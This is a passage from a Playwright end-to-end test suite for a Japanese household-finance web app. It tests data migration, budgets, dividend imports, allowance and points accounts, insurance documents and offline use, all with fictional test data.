      const tx = r.result.transaction(['meta', 'accounts', 'transactions'], 'readwrite');
      tx.objectStore('meta').put({ key: 'schemaVersion', value: 1 });
      tx.objectStore('meta').put({ key: 'settings', value: { theme: 'system', dividendGoalAnnual: 123000 } });
      tx.objectStore('accounts').put({ id: 'acc_old', name: '旧メイン銀行', type: 'bank', openingBalance: 500000, openingDate: '2026-01-01', valuation: 'flow' });
      tx.objectStore('transactions').put({ id: 'tx_old', date: '2026-12-03', type: 'expense', amount: 4321, accountId: 'acc_old', categoryId: null, payee: '旧データの支出' });
      tx.oncomplete = () => { r.result.close(); resolve(); };
      tx.onerror = () => reject(tx.error);
    };
    r.onerror = () => reject(r.error);
  }));
  await page.goto(`${BASE}#/tx`);
  await page.waitForSelector('.page-title');
  await waitText(page.locator('.tx-list'), /旧データの支出/);
  const info = await page.evaluate(() => new Promise((resolve) => {
    const r = indexedDB.open('moneypilot');
    r.onsuccess = () => {
      const db = r.result;
      const out = { version: db.version, stores: [...db.objectStoreNames] };
      db.transaction('meta').objectStore('meta').get('schemaVersion').onsuccess = (e) => { out.schema = e.target.result.value; db.close(); resolve(out); };
    };
  }));
  assert.equal(info.version, 3); // DB バージョン 1 → 2（給与明細）→ 3（保険）を段階的に作る
  assert.equal(info.schema, 3);
  assert.ok(info.stores.includes('payslips') && info.stores.includes('insurances'));
  await go(page, '#/dividends');
  await waitText(page.locator('.kpi-row'), /¥123,000/); // 設定も引き継ぐ
  await go(page, '#/payslips');
  await page.click('#btn-payslip-new');
  assert.equal(await page.locator('.sheet select').last().inputValue(), 'acc_old'); // 入金口座の既定は既存の銀行口座
  assert.deepEqual(problems, []);
  await ctx.close();
});

test('月の開始日: 25日にすると 11/25〜12/24 を 12 月として集計し、表示にも期間が出る', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/settings');
  await page.locator('#month-start-day').selectOption('25');
  await page.waitForSelector('.toast-msg');
  assert.match(await page.locator('#period-example').innerText(), /11\/25〜12\/24 を「12月」/);
  // 11/24（前の月）・11/25・12/08（今日）を登録
  for (const [date, amount] of [['2026-11-24', 1111], ['2026-11-25', 2222], ['2026-12-08', 3333]]) {
    await go(page, '#/entry');
    await page.fill('#entry-amount', String(amount));
    await page.locator('input[type="date"]').first().fill(date);
    await page.locator('input[type="date"]').first().dispatchEvent('change');
    await page.locator('.cat-chip', { hasText: '食費' }).first().click();
    await page.evaluate(() => document.getElementById('toast-root').replaceChildren());
    await page.click('#entry-save');
    await page.waitForSelector('.toast-msg');
    await page.waitForFunction(() => !location.hash.startsWith('#/entry'));
  }
  await go(page, '#/tx');
  assert.match(await page.locator('.month-label').innerText(), /2026年12月\s*11\/25〜12\/24/);
  assert.equal(await page.locator('.tx-row').count(), 2);
  await go(page, '#/home');
  await waitText(page.locator('#view'), /2026年12月（11\/25〜12\/24）の収支[\s\S]*¥5,555/);
  await go(page, '#/budget');
  assert.match(await page.locator('.month-label').innerText(), /11\/25〜12\/24/);
  // 再読み込み後も設定が残り、1日に戻すと暦月
  await go(page, '#/home');
  await page.reload();
  await page.waitForSelector('.page-dashboard');
  await waitText(page.locator('#view'), /11\/25〜12\/24/);
  await go(page, '#/settings');
  await page.locator('#month-start-day').selectOption('1');
  await page.waitForSelector('.toast-msg');
  await go(page, '#/home');
  await waitText(page.locator('#view'), /2026年12月の収支[\s\S]*¥3,333/);
  await check();
  await ctx.close();
});

test('配当カレンダーの出力を読み込んで保有銘柄に反映（口座の対応・再取り込みで更新と削除・取り消し）', async () => {
  const { ctx, page, check } = await open();
  const H = (code, name, shares, averageCost, account, broker, payments) => ({ code, name, shares, averageCost, account, broker, status: 'forecast', payments, source: '', period: '' });
  const file = (holdings) => JSON.stringify({ app: '配当カレンダー', format: 'dividend-calendar-backup', formatVersion: 1, storageKey: 'dividend-v1', exportedAt: '2026-12-09T04:28:00.000Z', holdings });
  const f1 = path.join(TMP, 'dividend-calendar-1.json');
  const f2 = path.join(TMP, 'dividend-calendar-2.json');
  fs.writeFileSync(f1, file([
    H('9901', 'テスト電機', 100, 1000, 'nisa', 'rakuten', [[3, 6, 20], [9, 12, 30]]),
    H('9902', 'テスト商事', 200, 500, 'tax', 'rakuten', [[3, 6, 10]]),
    H('9903', 'テスト食品', 10, 2000, 'tax', 'sbi', []),
  ]));
  fs.writeFileSync(f2, file([
    H('9901', 'テスト電機', 150, 1100, 'nisa', 'rakuten', [[3, 6, 20], [9, 12, 30]]),
    H('9902', 'テスト商事', 200, 500, 'tax', 'rakuten', [[3, 6, 10]]),
  ]));
  const importFile = async (f) => {
    await go(page, '#/assets');
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-divcal-import');
    await (await fc).setFiles(f);
    await page.waitForSelector('#divcal-preview');
  };
  await importFile(f1);
  const sheet = page.locator('.sheet');
  assert.match(await sheet.innerText(), /楽天証券・NISA（1 銘柄）[\s\S]*楽天証券・課税口座（1 銘柄）[\s\S]*SBI証券・課税口座（1 銘柄）/);
  assert.match(await page.locator('#divcal-summary').innerText(), /追加 3 件・更新 0 件/);
  assert.doesNotMatch(await page.locator('#divcal-preview').innerText(), /null/); // 表示しない欄が「null」と出ない
  // 楽天の課税口座は NISA と同じ新規口座にまとめる → 口座は 2 つ作られる
  await sheet.locator('select[data-group="rakuten:taxable"]').selectOption({ index: 0 });
  await sheet.getByRole('button', { name: '取り込む' }).click();
  await waitText(page.locator('.toast-msg').last(), /追加 3・更新 0/);
  const assets = page.locator('#view');
  await waitText(assets, /9901 テスト電機\s*NISA/);
  assert.match(await assets.innerText(), /楽天証券（NISA）/);
  assert.match(await assets.innerText(), /SBI証券（課税口座）/);
  // 取得額: 100×1,000 + 200×500 + 10×2,000 = 220,000、予想配当: 100×50 + 200×10 + 0 = 7,000
  assert.match(await assets.innerText(), /取得額合計\s*¥220,000/);
  assert.match(await assets.innerText(), /予想年間配当\s*¥7,000/);
  assert.match(await assets.innerText(), /取得利回り\s*3\.18%/);
  assert.doesNotMatch(await assets.innerText(), /現在値|null/);
  // 取り込み先の口座の残高 = 取得額の合計（楽天証券（NISA）は 100×1,000）
  await waitText(page.locator('.acc-groups'), /楽天証券（NISA）[\s\S]*?¥100,000/);
  // 再取り込み: 数量・取得単価の更新 1、変更なし 1、削除候補 1（前回の口座の対応を覚えている）
  await importFile(f2);
  assert.match(await page.locator('#divcal-summary').innerText(), /追加 0 件・更新 1 件・変更なし 1 件・削除候補 1 件/);
  assert.match(await page.locator('#divcal-preview').innerText(), /数量 100→150、取得単価 1,000→1,100/);
  await sheet.getByRole('button', { name: '取り込む' }).click();
  await waitText(page.locator('.toast-msg').last(), /追加 0・更新 1/);
  await waitText(assets, /予想年間配当\s*¥9,500/);
  assert.match(await assets.innerText(), /取得額合計\s*¥265,000/);
  await waitText(page.locator('.acc-groups'), /楽天証券（NISA）[\s\S]*?¥165,000/);
  // 同じ日に2回取り込んでも、残高の記録は口座ごとに1件
  await page.locator('.acc-row', { hasText: '楽天証券（NISA）' }).click();
  assert.equal(await page.locator('.sheet .plain-list li').count(), 1);
  await page.locator('.sheet').last().getByRole('button', { name: '閉じる' }).click();
  assert.doesNotMatch(await assets.innerText(), /テスト食品/);
  // 元に戻す
  await page.locator('.toast').last().getByRole('button', { name: '元に戻す' }).click();
  await waitText(assets, /テスト食品/);
  // 不正なファイルは拒否
  const bad = path.join(TMP, 'not-divcal.json');
  fs.writeFileSync(bad, JSON.stringify({ format: 'something-else' }));
  await go(page, '#/assets');
  const fc = page.waitForEvent('filechooser');
  await page.click('#btn-divcal-import');
  await (await fc).setFiles(bad);
  await waitText(page.locator('.toast-msg').last(), /配当カレンダーの出力ファイルではありません/);
  await check();
  await ctx.close();
});

test('保有銘柄の取得額を投資口座の残高に反映（既存データは 1 回の操作、以後は追加・編集・削除で自動）', async () => {
  const { ctx, page, check } = await open();
  await restoreDemo(page); // 架空データ: サンプル証券に 3 銘柄（取得額 720,000 + 760,000 + 2,280,000 = 3,760,000）、残高は過去の評価額 + その後の入出金
  await go(page, '#/assets');
  const accRow = page.locator('.acc-row', { hasText: 'サンプル証券' });
  assert.doesNotMatch(await accRow.innerText(), /¥3,760,000/);
  const notice = page.locator('#holdings-sync-notice');
  assert.match(await notice.innerText(), /口座の残高に反映されていません（サンプル証券）/);
  await page.click('#btn-holdings-sync');
  assert.match(await page.locator('.sheet').last().innerText(), /サンプル証券: ¥3,760,000/);
  await page.getByRole('button', { name: '反映する' }).click();
  await waitText(accRow, /¥3,760,000/);
  assert.equal(await notice.count(), 0, '反映後は案内を出さない');
  // 編集: サンプル商事 200 → 300 株（+380,000）で自動反映
  const editShares = async (name, shares) => {
    await page.locator('.link-btn', { hasText: name }).click();
    await page.locator('.sheet label.field:has-text("保有数量") input').fill(String(shares));
    await page.evaluate(() => document.getElementById('toast-root').replaceChildren());
    await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
    await waitText(page.locator('.toast-msg').last(), /口座の残高も取得額で更新/);
  };
  await editShares('サンプル商事', 300);
  await waitText(accRow, /¥4,140,000/);
  // 元に戻すと残高も戻る
  await page.locator('.toast').last().getByRole('button', { name: '元に戻す' }).click();
  await waitText(accRow, /¥3,760,000/);
  // 削除: サンプル電機（-720,000）
  await page.locator('.link-btn', { hasText: 'サンプル電機' }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除' }).click();
  await waitText(accRow, /¥3,040,000/);
  // 同じ日の記録は口座ごとに 1 件（置き換え）
  await accRow.click();
  assert.equal(await page.locator('.sheet .plain-list li', { hasText: '取得額' }).count(), 1);
  assert.match(await page.locator('.sheet .plain-list li', { hasText: '取得額' }).innerText(), /12\/8[\s\S]*¥3,040,000/);
  await page.locator('.sheet').last().getByRole('button', { name: '閉じる' }).click();
  // 証券口座が未設定の銘柄は案内を出す
  await page.locator('#view').getByRole('button', { name: '銘柄を追加' }).click();
  await page.locator('.sheet label.field:has-text("銘柄名") input').fill('口座なしテスト');
  await page.locator('.sheet label.field:has-text("保有数量") input').fill('10');
  await page.locator('.sheet').last().getByRole('button', { name: '保存' }).click();
  await waitText(page.locator('#view'), /証券口座が未設定の銘柄が 1 件あります/);
  assert.match(await accRow.innerText(), /¥3,040,000/);
  await check();
  await ctx.close();
});

test('おこづかい: 家計とは別枠（受け取りは家計の支出、使い道は家計に含めない、純資産にも含めない）', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/allowance');
  await page.click('#btn-allowance-start');
  await waitText(page.locator('#allowance-kpi'), /残高\s*¥0/);
  // 家計（メイン銀行）から 30,000 円を受け取る
  await page.click('#btn-allowance-receive');
  await page.fill('#allowance-amount', '30000');
  assert.equal(await page.locator('.sheet select[aria-label="家計の口座"] option:checked').innerText(), 'メイン銀行'); // 出金元の既定は銀行
  await page.locator('.sheet').last().getByRole('button', { name: '記録する' }).click();
  await waitText(page.locator('#allowance-kpi'), /受け取り\s*¥30,000/);
  // おこづかいで 1,200 円使う（入力画面はおこづかいの財布が選ばれている）
  await page.click('#btn-allowance-expense');
  await page.waitForSelector('#entry-amount');
  await page.fill('#entry-amount', '1200');
  await page.locator('input[list="payee-list"]').fill('本屋（おこづかい）');
  await page.fill('#entry-item', '文庫本');
  await page.locator('.cat-chip', { hasText: '趣味・娯楽' }).first().click();
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/allowance'));
  await waitText(page.locator('#allowance-kpi'), /使ったお金\s*¥1,200/);
  assert.match(await page.locator('#allowance-kpi').innerText(), /残高\s*¥28,800/);
  assert.match(await page.locator('#allowance-list').innerText(), /本屋（おこづかい） ・ 文庫本[\s\S]*-¥1,200[\s\S]*メイン銀行 → おこづかい（財布）[\s\S]*\+¥30,000/);
  // 家計の支出 2,000 円（入力の既定口座はおこづかいの財布にならない）
  await go(page, '#/entry');
  assert.doesNotMatch(await page.locator('label.field:has-text("支払元") select, label.field:has-text("口座") select').first().locator('option:checked').innerText(), /おこづかい/);
  await addTx(page, { type: 'expense', amount: 2000, payee: 'スーパー', category: '食費' });
  // 家計の収支: 支出 = 2,000 + おこづかいへ 30,000。おこづかいの中の 1,200 は含めない
  await go(page, '#/tx');
  await waitText(page.locator('.kpi-row'), /支出\s*¥32,000/);
  const txText = await page.locator('.tx-list').innerText();
  assert.doesNotMatch(txText, /本屋（おこづかい）/);
  assert.match(txText, /おこづかい/);
  await go(page, '#/home');
  assert.match(await page.locator('#view').innerText(), /¥32,000/);
  // 分析のカテゴリにも「おこづかい」として出る
  await go(page, '#/reports');
  await waitText(page.locator('#view'), /おこづかい/);
  // 資産: おこづかいの口座は出さず、純資産にも含めない（メイン銀行 -30,000、財布 -2,000）
  await go(page, '#/assets');
  const assetsText = await page.locator('.acc-groups').innerText();
  assert.doesNotMatch(assetsText, /おこづかい（財布）/);
  assert.match(await page.locator('.kpi-row').first().innerText(), /純資産\s*-¥32,000/);
  // おこづかいの取引を編集すると、おこづかい画面に戻る
  await go(page, '#/allowance');
  await page.locator('#allowance-list a', { hasText: '本屋（おこづかい）' }).click();
  await page.fill('#entry-amount', '1500');
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/allowance'));
  await waitText(page.locator('#allowance-kpi'), /残高\s*¥28,500/);
  await check();
  await ctx.close();
});

/** 架空のスキャン画像（JPEG、横長 3000×2000）をブラウザの canvas で作る */
async function makeScanJpeg(page, w = 3000, hgt = 2000) {
  const b64 = await page.evaluate(([w, hgt]) => {
    const c = document.createElement('canvas');
    c.width = w; c.height = hgt;
    const g = c.getContext('2d');
    g.fillStyle = '#f4f1e8'; g.fillRect(0, 0, w, hgt);
    g.fillStyle = '#123'; for (let i = 0; i < 20; i += 1) g.fillRect(150, 150 + i * 80, w - 300 - (i % 3) * 400, 24);
    return c.toDataURL('image/jpeg', 0.8).split(',')[1];
  }, [w, hgt]);
  return Buffer.from(b64, 'base64');
}

test('保険: 契約メモ・書類（写真・PDF）の保存と表示・年間保険料・保険料の定期取引', async () => {
  const { ctx, page, check } = await open();
  const jpeg = await makeScanJpeg(page);
  const pdf = makeScanPdf(await makeScanJpeg(page, 1240, 1754), 1240, 1754);
  await go(page, '#/insurance');
  await page.click('#btn-insurance-add');
  await page.fill('#ins-name', 'テスト医療保険');
  await page.locator('label.field:has-text("保険会社") input').fill('テスト生命（架空）');
  await page.locator('label.field:has-text("種類") select').selectOption('medical');
  await page.locator('label.field:has-text("被保険者") input').fill('被保険者テスト');
  await page.locator('label.field:has-text("保障内容") textarea').fill('入院日額 5,000 円（架空）');
  await page.fill('#ins-premium', '3000');
  await page.fill('#ins-payday', '27');
  assert.ok(await page.locator('label.field:has-text("支払月")').isHidden(), '月払いでは支払月を出さない');
  await page.locator('#ins-account').selectOption({ label: 'メイン銀行' });
  await page.locator('label.toggle', { hasText: '定期取引で自動記録' }).click();
  // 写真（縮小して保存）と PDF
  for (const f of [{ name: 'policy-photo.png', mimeType: 'image/jpeg', buffer: jpeg }, { name: 'policy.pdf', mimeType: 'application/pdf', buffer: Buffer.from(pdf) }]) {
    const fc = page.waitForEvent('filechooser');
    await page.click('#btn-ins-file');
    await (await fc).setFiles(f);
    await waitText(page.locator('#ins-files'), new RegExp(f.name === 'policy.pdf' ? 'policy\\.pdf' : 'policy-photo\\.jpg'));
  }
  await page.click('#ins-save');
  await page.waitForFunction(() => location.hash === '#/insurance');
  await waitText(page.locator('#insurance-kpi'), /年間保険料\s*¥36,000/);
  assert.match(await page.locator('#insurance-list').innerText(), /テスト医療保険[\s\S]*定期取引[\s\S]*添付 2/);
  // 保険料の定期取引（明日以降の支払日 12/27 から）
  await go(page, '#/recurring');
  await waitText(page.locator('#view'), /保険料: テスト生命（架空） テスト医療保険[\s\S]*次回 2026\/12\/27/);
  // 書類の表示（canvas。CSP の違反がないこと）
  await go(page, '#/insurance');
  await page.locator('#insurance-list a', { hasText: 'テスト医療保険' }).click();
  await page.locator('#ins-files .link-btn', { hasText: 'policy.pdf' }).click();
  await page.waitForSelector('#doc-view canvas.doc-page', { timeout: 15000 });
  const pdfPixels = await page.evaluate(() => { const c = document.querySelector('#doc-view canvas'); const d = c.getContext('2d').getImageData(c.width / 2, c.height / 2, 1, 1).data; return [c.width > 100, d[3]]; });
  assert.deepEqual(pdfPixels, [true, 255]);
  await page.locator('.sheet').last().locator('.sheet-actions').getByRole('button', { name: '閉じる' }).click();
  await page.locator('#ins-files .link-btn', { hasText: 'policy-photo.jpg' }).click();
  await page.waitForSelector('#doc-view canvas.doc-page');
  assert.deepEqual(await page.evaluate(() => { const c = document.querySelector('#doc-view canvas'); return [c.width, c.height]; }), [2400, 1600]); // 長辺 2400px に縮小
  await page.locator('.sheet').last().locator('.sheet-actions').getByRole('button', { name: '閉じる' }).click();
  // バックアップに保険と書類が入る
  await go(page, '#/settings');
  const dl = page.waitForEvent('download');
  await page.click('#btn-backup');
  const backup = JSON.parse(fs.readFileSync(await (await dl).path(), 'utf8'));
  assert.equal(backup.schemaVersion, 3);
  assert.equal(backup.data.insurances[0].coverage, '入院日額 5,000 円（架空）');
  assert.deepEqual(backup.data.attachments.map((f) => f.mime).sort(), ['application/pdf', 'image/jpeg']);
  // 連携をやめると定期取引を削除。削除すると書類も消える（元に戻すで戻る）
  await go(page, '#/insurance');
  await page.locator('#insurance-list a', { hasText: 'テスト医療保険' }).click();
  await page.locator('label.toggle', { hasText: '定期取引で自動記録' }).click();
  await page.click('#ins-save');
  await page.waitForFunction(() => location.hash === '#/insurance');
  await go(page, '#/recurring');
  assert.doesNotMatch(await page.locator('#view').innerText(), /保険料: /);
  await go(page, '#/insurance');
  await page.locator('#insurance-list a', { hasText: 'テスト医療保険' }).click();
  await page.getByRole('button', { name: '削除', exact: true }).click();
  await page.locator('.sheet').last().getByRole('button', { name: '削除' }).click();
  await waitText(page.locator('#view'), /保険の契約内容と、保険証券/);
  await page.locator('.toast').last().getByRole('button', { name: '元に戻す' }).click();
  await waitText(page.locator('#insurance-list'), /テスト医療保険[\s\S]*添付 2/);
  await check();
  await ctx.close();
});

test('v0.9.0 のデータ（DB バージョン 2・スキーマ 2）を引き継いで起動し、保険とおこづかいを使える', async () => {
  const ctx = await browser.newContext({ viewport: { width: 390, height: 844 }, serviceWorkers: 'block' });
  const page = await ctx.newPage();
  await page.clock.setFixedTime(FIXED);
  const problems = [];
  page.on('console', (m) => { if (m.type() === 'error') problems.push(m.text()); });
  page.on('pageerror', (e) => problems.push(e.message));
  await page.goto(`${BASE}manifest.webmanifest`);
  await page.evaluate(() => new Promise((resolve, reject) => {
    const v2 = ['accounts', 'categories', 'transactions', 'recurring', 'templates', 'budgets', 'valuations', 'holdings', 'dividends', 'bonuses', 'rules', 'attachments', 'payslips'];
    const r = indexedDB.open('moneypilot', 2);
    r.onupgradeneeded = () => { r.result.createObjectStore('meta', { keyPath: 'key' }); for (const n of v2) r.result.createObjectStore(n, { keyPath: 'id' }); };
    r.onsuccess = () => {
      const tx = r.result.transaction(['meta', 'accounts', 'transactions', 'holdings', 'valuations'], 'readwrite');
      tx.objectStore('meta').put({ key: 'schemaVersion', value: 2 });
      tx.objectStore('meta').put({ key: 'settings', value: { theme: 'system', monthStartDay: 1, dividendGoalAnnual: 45000 } });
      tx.objectStore('accounts').put({ id: 'acc_v2bank', name: 'v2 銀行', type: 'bank', openingBalance: 800000, openingDate: '2026-01-01', valuation: 'flow', includeInNetWorth: true, archived: false, order: 0 });
      tx.objectStore('accounts').put({ id: 'acc_v2sec', name: 'v2 証券', type: 'securities', openingBalance: 0, openingDate: '2026-01-01', valuation: 'snapshot', includeInNetWorth: true, archived: false, order: 1 });
      tx.objectStore('transactions').put({ id: 'tx_v2', date: '2026-12-02', type: 'expense', amount: 1234, accountId: 'acc_v2bank', categoryId: null, payee: 'v2 の支出' });
      tx.objectStore('holdings').put({ id: 'hold_v2', name: 'v2 銘柄', code: '9999', assetClass: 'stock_jp', accountId: 'acc_v2sec', shares: 100, avgCost: 1000, price: 0, dividendPerShare: 10 });
      tx.objectStore('valuations').put({ id: 'val_v2', accountId: 'acc_v2sec', date: '2026-12-01', value: 100000, source: 'holdings-cost', note: '' });
      tx.oncomplete = () => { r.result.close(); resolve(); };
      tx.onerror = () => reject(tx.error);
    };
    r.onerror = () => reject(r.error);
  }));
  await page.goto(`${BASE}#/assets`);
  await page.waitForSelector('.page-title');
  await waitText(page.locator('.kpi-row').first(), /純資産\s*¥898,766/); // 800,000 - 1,234 + 100,000（データはそのまま）
  const info = await page.evaluate(() => new Promise((resolve) => {
    const r = indexedDB.open('moneypilot');
    r.onsuccess = () => {
      const db = r.result;
      const out = { version: db.version, stores: [...db.objectStoreNames] };
      db.transaction('meta').objectStore('meta').get('schemaVersion').onsuccess = (e) => { out.schema = e.target.result.value; db.close(); resolve(out); };
    };
  }));
  assert.deepEqual([info.version, info.schema, info.stores.includes('insurances')], [3, 3, true]);
  await go(page, '#/tx');
  await waitText(page.locator('.tx-list'), /v2 の支出/);
  await go(page, '#/dividends');
  await waitText(page.locator('.kpi-row'), /¥45,000/);
  await go(page, '#/allowance');
  await page.click('#btn-allowance-start');
  await waitText(page.locator('#allowance-kpi'), /残高\s*¥0/);
  await go(page, '#/insurance');
  await waitText(page.locator('#view'), /保険の契約内容と、保険証券/);
  assert.deepEqual(problems, []);
  await ctx.close();
});

test('ポイント: 資産とは別枠（収支には含める）、支払方法「ポイント」で支払元をポイントの口座に、残高修正の後の入力も反映', async () => {
  const { ctx, page, check } = await open();
  // ポイントの口座を追加（開始残高 1,000）
  await go(page, '#/accounts?new=1');
  await page.locator('label.field:has-text("口座名") input').fill('テストポイント');
  await page.locator('label.field:has-text("種別") select').selectOption('points');
  assert.ok(await page.locator('#points-note').isVisible());
  assert.equal(await page.getByText('総資産・純資産の集計に含める').isVisible(), false);
  await page.locator('label.field:has-text("開始時点の残高") input').fill('1000');
  await page.getByRole('button', { name: '保存' }).click();
  await page.waitForFunction(() => location.hash === '#/accounts');
  assert.match(await page.locator('#view').innerText(), /ポイント（資産に含めない）[\s\S]*テストポイント/);
  // 資産: 総資産・純資産に含めず、別枠に表示
  await go(page, '#/assets');
  await waitText(page.locator('#points-list'), /合計\s*¥1,000[\s\S]*テストポイント/);
  assert.match(await page.locator('.kpi-row').first().innerText(), /総資産\s*¥0[\s\S]*純資産\s*¥0/);
  assert.doesNotMatch(await page.locator('.acc-groups').first().innerText(), /テストポイント/);
  // 入力: 支払方法「ポイント」を選ぶと支払元がポイントの口座になり、残高から減る
  await go(page, '#/entry');
  await page.fill('#entry-amount', '300');
  await page.locator('details.more-fields summary').click();
  await page.locator('label.field:has-text("支払方法") select').selectOption('ポイント');
  await waitText(page.locator('#pm-hint'), /テストポイント/);
  assert.equal(await page.locator('label.field:has(.field-label:text-is("支払元")) select option:checked').innerText(), 'テストポイント');
  await page.locator('.cat-chip', { hasText: '食費' }).first().click();
  await page.click('#entry-save');
  await page.waitForFunction(() => !location.hash.startsWith('#/entry'));
  await go(page, '#/assets');
  await waitText(page.locator('#points-list'), /合計\s*¥700/);
  assert.match(await page.locator('.kpi-row').first().innerText(), /純資産\s*¥0/);
  // 残高を修正（5,000）した後、同じ日にポイントで 200 円払うと 4,800
  await page.locator('#points-list .acc-row', { hasText: 'テストポイント' }).click();
  await page.getByRole('button', { name: '残高を修正' }).click();
  await page.locator('.sheet').last().locator('label.field:has-text("現在の残高") input').fill('5000');
  await page.locator('.sheet').last().getByRole('button', { name: '記録' }).click();
  await waitText(page.locator('#points-list'), /合計\s*¥5,000/);
  await page.clock.setFixedTime(new Date(FIXED.getTime() + 60_000)); // 1 分後に入力する（同じ日付）
  await addTx(page, { amount: 200, payee: 'ポイント払い', category: '食費', from: 'テストポイント' });
  await go(page, '#/assets');
  await waitText(page.locator('#points-list'), /合計\s*¥4,800/);
  // ポイントの獲得（ポイントの口座への収入）も残高には反映
  await addTx(page, { type: 'income', amount: 100, payee: 'ポイント獲得', from: 'テストポイント' });
  await go(page, '#/assets');
  await waitText(page.locator('#points-list'), /合計\s*¥4,900/);
  // ポイント払い・ポイントの獲得も家計の収支に含める（v0.15.0。資産・純資産には含めない）
  await addTx(page, { amount: 1000, payee: '現金の買い物', category: '食費', from: '財布' });
  await go(page, '#/tx');
  await waitText(page.locator('.kpi-row'), /収入\s*¥100[\s\S]*支出\s*¥1,500/);
  await check();
  await ctx.close();
});

test('ポイント併用: 総額のうち一部をポイントで支払う（2 件の取引・残高・収支・編集・併用の解除・削除）', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/accounts?new=1');
  await page.locator('label.field:has-text("口座名") input').fill('テストポイント');
  await page.locator('label.field:has-text("種別") select').selectOption('points');
  await page.locator('label.field:has-text("開始時点の残高") input').fill('1000');
  await page.getByRole('button', { name: '保存' }).click();
  await page.waitForFunction(() => location.hash === '#/accounts');
  const balances = async () => {
    await go(page, '#/assets');
    await page.waitForSelector('#points-list');
    return { points: await page.locator('#points-list .acc-group-head .amount').innerText(), wallet: await page.locator('.acc-row', { hasText: '財布' }).locator('.amount').innerText() };
  };
  // 1,000 円の買い物のうち 300 ポイントを使う
  await go(page, '#/entry');
  await page.fill('#entry-amount', '1000');
  await page.locator('label.field:has-text("支払元") select').first().selectOption({ label: '財布' });
  await page.locator('input[list="payee-list"]').fill('テスト商店');
  await page.locator('.cat-chip', { hasText: '食費' }).first().click();
  await page.getByText('ポイントを併用する').click();
  await page.fill('#entry-split-points', '300');
  await waitText(page.locator('#entry-split-hint'), /財布から ¥700、テストポイントから 300 ポイント（合計 ¥1,000）/);
  await page.click('#entry-save');
  await page.waitForFunction(() => !location.hash.startsWith('#/entry'));
  assert.deepEqual(await balances(), { points: '¥700', wallet: '-¥700' });
  await go(page, '#/tx');
  await waitText(page.locator('.kpi-row'), /支出\s*¥1,000/);
  assert.equal(await page.locator('.tx-row', { hasText: 'ポイント併用' }).count(), 2);
  // ポイント側の行を開いても、総額と併用したポイントで編集できる（400 ポイントに変更）
  await page.locator('.tx-row', { hasText: 'テスト商店' }).filter({ hasText: '¥300' }).click();
  await page.waitForSelector('#entry-split-points');
  assert.equal(await page.inputValue('#entry-amount'), '1,000');
  assert.equal(await page.inputValue('#entry-split-points'), '300');
  await page.fill('#entry-split-points', '400');
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/tx'));
  assert.deepEqual(await balances(), { points: '¥600', wallet: '-¥600' });
  // 併用をやめると 1 件（財布から 1,000 円）になる
  await go(page, '#/tx');
  await page.locator('.tx-row', { hasText: 'テスト商店' }).first().click();
  await page.waitForSelector('#entry-split-points');
  await page.getByText('ポイントを併用する').click();
  assert.equal(await page.locator('#entry-split-points').count(), 0);
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/tx'));
  assert.deepEqual(await balances(), { points: '¥1,000', wallet: '-¥1,000' });
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  // もう一度併用して保存 → 削除すると 2 件とも消える
  await page.locator('.tx-row', { hasText: 'テスト商店' }).first().click();
  await page.getByText('ポイントを併用する').click();
  await page.fill('#entry-split-points', '250');
  await page.click('#entry-save');
  await page.waitForFunction(() => location.hash.startsWith('#/tx'));
  assert.equal(await page.locator('.tx-row', { hasText: 'ポイント併用' }).count(), 2);
  await page.locator('.tx-row', { hasText: 'テスト商店' }).first().click();
  await page.getByRole('button', { name: '削除' }).click();
  await page.locator('.dialog, .sheet, [role="dialog"]').last().getByRole('button', { name: '削除' }).click();
  await page.waitForFunction(() => location.hash.startsWith('#/tx'));
  assert.deepEqual(await balances(), { points: '¥1,000', wallet: '¥0' });
  // ポイント以上の額や、支払元がポイントの口座のときは保存しない
  await go(page, '#/entry');
  await page.fill('#entry-amount', '500');
  await page.getByText('ポイントを併用する').click();
  await page.fill('#entry-split-points', '500');
  await waitText(page.locator('#entry-split-hint'), /少なく/);
  await check();
  await ctx.close();
});

test('予算設定と着地予測、定期取引の自動登録', async () => {
  const { ctx, page, check } = await open();
  await go(page, '#/budget');
  await page.getByRole('button', { name: '予算を設定' }).first().click();
  await page.locator('.sheet input[aria-label="食費の予算"]').fill('50000');
  await page.locator('.sheet').getByRole('button', { name: '保存' }).click();
  await page.waitForSelector('.toast-msg');
  await addTx(page, { type: 'expense', amount: 20000, payee: '食料品店', category: '食費' });
  await go(page, '#/budget');
  const text = await page.locator('.budget-list').innerText();
  assert.match(text, /食費[\s\S]*¥20,000[\s\S]*¥50,000/);
  assert.match(text, /残り ¥30,000/);
  // 定期取引: 2026-10-27 開始の毎月27日 → 10/27, 11/27 の2件が登録される
  await go(page, '#/recurring?new=1');
  await page.locator('label:has-text("名称") input').fill('テスト家賃');
  await page.locator('label:has-text("金額") input').fill('80000');
  await page.locator('label:has-text("日（31=月末）") input').fill('27');
  await page.locator('label:has-text("開始日") input').fill('2026-10-27');
  await page.getByRole('button', { name: '保存' }).click();
  await page.waitForSelector('.toast-msg');
  assert.match(await toastText(page), /2件を登録/);
  await go(page, '#/tx');
  await page.locator('.month-label').click(); // すべての期間
  assert.equal(await page.locator('.tx-row:has-text("¥80,000")').count(), 2);
  await check();
  await ctx.close();
});

test('オフラインでも起動できる（Service Worker）', async () => {
  const { ctx, page, check } = await open({ sw: true, clock: false });
  await page.evaluate(async () => { await navigator.serviceWorker.ready; });
  await page.reload();
  await page.waitForFunction(() => navigator.serviceWorker.controller != null);
  await addTx(page, { type: 'expense', amount: 4321, payee: 'オフライン前' });
  await ctx.setOffline(true);
  await page.reload();
  await page.waitForSelector('.page-dashboard');
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 1);
  await addTx(page, { type: 'expense', amount: 1111, payee: 'オフライン中' });
  await go(page, '#/tx');
  assert.equal(await page.locator('.tx-row').count(), 2);
  await ctx.setOffline(false);
  await check();
  await ctx.close();
});

